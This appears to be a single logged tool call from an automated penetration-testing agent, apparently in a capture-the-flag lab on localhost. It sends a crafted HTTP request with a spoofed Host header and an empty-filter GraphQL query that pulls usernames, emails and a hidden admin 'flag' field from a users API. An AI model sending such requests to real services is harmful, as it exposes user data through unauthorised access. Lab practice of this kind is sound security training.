# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 Host: goodyoutriedsomethingelse.com 的空过滤查询，验证第二个域下 admin2 的 flag 是否被服务端填充","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","packet":"POST http://127.0.0.1:5003/api/users HTTP/1.1\r\nHost: goodyoutriedsomethingelse.com\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/json\r\nContent-Length: 85\r\n\r\n{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{}\\\") { username email flag } }\"}","save-packet":true,"timeout":10},"identifier":"packet_host_good_domain"}
```

